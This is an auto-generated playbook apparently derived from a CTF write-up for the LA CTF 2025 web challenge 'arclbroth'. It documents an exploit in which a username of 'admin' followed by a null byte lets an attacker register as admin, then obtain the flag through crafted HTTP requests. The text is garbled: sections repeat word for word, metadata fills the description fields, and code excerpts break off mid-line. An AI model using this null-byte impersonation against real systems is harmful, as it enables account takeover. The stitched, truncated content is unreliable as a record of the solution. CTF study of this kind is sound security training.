# arclbroth

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A3A8B98215C7025`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2025/web/arclbroth/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2025/web/arclbroth/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** LA CTF 2025
**Difficulty:** 

## Description

Contributor: @siunam, @ensy.zip, @ozetta, @YMD Solved by: @siunam 39 solves / 369 points Author: @r2uwu2 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Contributor: @siunam, @ensy.zip, @ozetta, @YMD Solved by: @siunam 39 solves / 369 points Author: @r2uwu2 Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for arclbroth and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, strings, file

## Phases

### enumeration: Enumeration

Index page: Let's try to register a new account! After registering a new account, we'll be redirected to /game/, which is a simple web game. If we click the "Brew Broth" button, it'll combine 2 arcs and return a new one: Burp Suite HTTP history: When we clicked that button, it'll send a POST request to /brew, and the server respond us with a JSON object. If we click the "Replenish Arcs" button, it'll reset our number of arcs to 10: Burp Suite HTTP history: When we clicked that button, it'll send

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2025/web/arclbroth)-[2025.02.11|15:49:24(HKT)]
└> file arclbroth.zip
arclbroth.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2025/web/arclbroth)-[2025.02.11|15:49:25(HKT)]
└> unzip arclbroth.zip
Archive:  arclbroth.zip
  inflating: app.js
  inflating: Dockerfile
  inflating: package.json
  inflating: package-lock.json
   creating: site/
  inflating: site/index.html
  inflating: site/style.css
  inflating: site/main.js
   creating: site/img/
  inflating: site/img/bulrboo.png
   creating: site/game/
  inflating: site/game/index.html
  inflating: site/game/style.css
  inflating: site/game/game.js
```

**Expected:** const { init: initDb, sql} = require('secure-sqlite');
[...]
const flag = process.env.FLAG ?? '<REDACTED_FLAG>';
[...]
app.post('/brew', (req, res) => {
  [...]
  const { arcs, username } = res.locals.user;

  if (arcs  {
  [...]
  const { username } = res.locals.user;
  const arcs = username === 'admin' ? 100 : 10
  sql`UPDATE users SET arcs=${arcs}`;
  res.json({ success: true, arcs });
});
...
app.post('/register', (req, res) => {
  const username = req.body.username;
  const password = <REDACTED_SECRET>;

  if (!username || typeof username !== 'string') {
    res.status(400).json({ err: 'provide a username owo' });
    return;
  }

  if (!password || typeof password !== 'string') {
    res.status(400).json({ err: 'provide a password uwu' });
    return;
  }
  [...]
});
...
app.post('/register', (req, r

### enumeration: Enumeration (command 2)

Index page: Let's try to register a new account! After registering a new account, we'll be redirected to /game/, which is a simple web game. If we click the "Brew Broth" button, it'll combine 2 arcs and return a new one: Burp Suite HTTP history: When we clicked that button, it'll send a POST request to /brew, and the server respond us with a JSON object. If we click the "Replenish Arcs" button, it'll reset our number of arcs to 10: Burp Suite HTTP history: When we clicked that button, it'll send

```javascript
const ffi = require('ffi-napi');
const ref = require('ref-napi');
```

**Expected:** const { init: initDb, sql} = require('secure-sqlite');
[...]
const flag = process.env.FLAG ?? '<REDACTED_FLAG>';
[...]
app.post('/brew', (req, res) => {
  [...]
  const { arcs, username } = res.locals.user;

  if (arcs  {
  [...]
  const { username } = res.locals.user;
  const arcs = username === 'admin' ? 100 : 10
  sql`UPDATE users SET arcs=${arcs}`;
  res.json({ success: true, arcs });
});
...
app.post('/register', (req, res) => {
  const username = req.body.username;
  const password = <REDACTED_SECRET>;

  if (!username || typeof username !== 'string') {
    res.status(400).json({ err: 'provide a username owo' });
    return;
  }

  if (!password || typeof password !== 'string') {
    res.status(400).json({ err: 'provide a password uwu' });
    return;
  }
  [...]
});
...
app.post('/register', (req, r

### exploitation: Exploitation

Armed with above information, we can try to send the following POST request to route /register: Response: Oh nice! It worked! To get the flag, we need to first reset our numbers of arc to 100 via sending this POST request: Then, send a POST request to /brew: Response: Flag: <REDACTED_FLAG>

Documented artifact:
POST /replenish HTTP/2
Host: arclbroth-xdt9d.instancer.lac.tf
Cookie: session=139520655927309
Content-Type: application/json
Content-Length: 0

**Expected:** POST /register HTTP/2
Host: arclbroth-xdt9d.instancer.lac.tf
Content-Type: application/json
Content-Length: 48

{"username":"admin\u0000","password":"anything"}
...
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Date: Tue, 11 Feb 2025 08:33:21 GMT
Etag: W/"10-oV4hJxRVSENxc/wX8+mA4/Pe4tA"
Set-Cookie: session=139520655927309; Path=/
X-Powered-By: Express
Content-Length: 16

{"success":true}
...
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Date: Tue, 11 Feb 2025 08:34:25 GMT
Etag: W/"4c-x32qd/XAH6LqQjlHN9VseXw0Px0"
X-Powered-By: Express
Content-Length: 76

{"broth":"<REDACTED_FLAG>","arcs":50}

### exploitation: Exploitation (command 2)

Armed with above information, we can try to send the following POST request to route /register: Response: Oh nice! It worked! To get the flag, we need to first reset our numbers of arc to 100 via sending this POST request: Then, send a POST request to /brew: Response: Flag: <REDACTED_FLAG>

Documented artifact:
POST /brew HTTP/2
Host: arclbroth-xdt9d.instancer.lac.tf
Cookie: session=139520655927309
Content-Type: application/json
Content-Length: 0

**Expected:** POST /register HTTP/2
Host: arclbroth-xdt9d.instancer.lac.tf
Content-Type: application/json
Content-Length: 48

{"username":"admin\u0000","password":"anything"}
...
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Date: Tue, 11 Feb 2025 08:33:21 GMT
Etag: W/"10-oV4hJxRVSENxc/wX8+mA4/Pe4tA"
Set-Cookie: session=139520655927309; Path=/
X-Powered-By: Express
Content-Length: 16

{"success":true}
...
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Date: Tue, 11 Feb 2025 08:34:25 GMT
Etag: W/"4c-x32qd/XAH6LqQjlHN9VseXw0Px0"
X-Powered-By: Express
Content-Length: 76

{"broth":"<REDACTED_FLAG>","arcs":50}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2025/web/arclbroth/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2025/web/arclbroth/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
